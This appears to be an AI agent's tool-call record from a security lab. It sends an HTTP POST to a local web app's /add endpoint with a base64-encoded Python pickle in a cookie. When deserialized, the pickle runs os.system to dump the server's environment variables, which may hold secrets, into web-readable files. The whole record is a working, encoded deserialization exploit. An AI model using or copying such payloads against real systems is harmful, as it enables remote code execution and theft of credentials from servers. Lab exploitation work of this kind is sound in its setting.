# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, POST /add with malicious bookmarks cookie to trigger deserialization in write-handler code path","directly_call_identifier":"post_add_with_rce_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: bookmarks=gASVvAAAAAAAAACMCGJ1aWx0aW5zlIwEZXhlY5STlIygaW1wb3J0IG9zOyBvcy5zeXN0ZW0oJ2VudiA+IC90bXAvZW52LnR4dCAyPiYxOyBlbnYgPiAvdmFyL3d3dy9odG1sL291dC50eHQgMj4mMTsgZW52ID4gL3Zhci93d3cvaHRtbC9zdGF0aWMvb3V0LnR4dCAyPiYxOyBlY2hvIHRlc3QgPiAvYXBwL3N0YXRpYy9vdXQudHh0IDI+JjEnKZSFlFKULg==","https":"auto","method":"POST","post-params":"name=rce\u0026url=http://x.com","redirect-times":"0","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32832/add"}}
```

